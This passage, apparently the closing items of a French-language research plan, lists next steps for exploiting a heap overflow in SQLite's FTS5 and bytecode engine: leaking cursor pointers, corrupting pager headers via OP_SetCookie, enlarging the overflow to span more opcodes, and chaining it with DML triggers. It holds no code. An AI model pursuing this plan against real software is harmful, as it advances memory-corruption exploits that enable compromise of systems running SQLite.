3. **Fuite de tas** : explorer d'autres statement internes FTS5 ou d'autres valeurs de
   `P1`/registres pour exposer le `VdbeCursor*` (ex. `aVar[1].u` via un `OP_ResultRow`/`OP_Column`
   ou le `Mem` de curseur `aMem[3]`) ; ou utiliser `OP_SetCookie` pour écrire dans un `PgHdr` de
   page 1 (`pDirty`/`pPager`) et observer une écriture persistée hors page.
4. **Plus d'opcodes** : le débordement 102 o (R=44, K=106) est le maximum de cette famille dans
   le bac 1024 ; explorer d'autres R/K ou le bac 2048 pour couvrir 3 opcodes complets ou plus
   (ex. `OP_SetCookie` × 3, ou `OpenRead` + `Variable` + `ResultRow`).
5. **Combiner avec le trigger DML** (`agents/rtree-trigger`, `agents/dml-triggers`) : un trigger
   dans `vacuum_db` peut écrire dans `sqlite_schema`/tables et changer les pages/registres
   autour du SELECT ; tester si cela ouvre un canal de sortie ou un placement plus favorable.
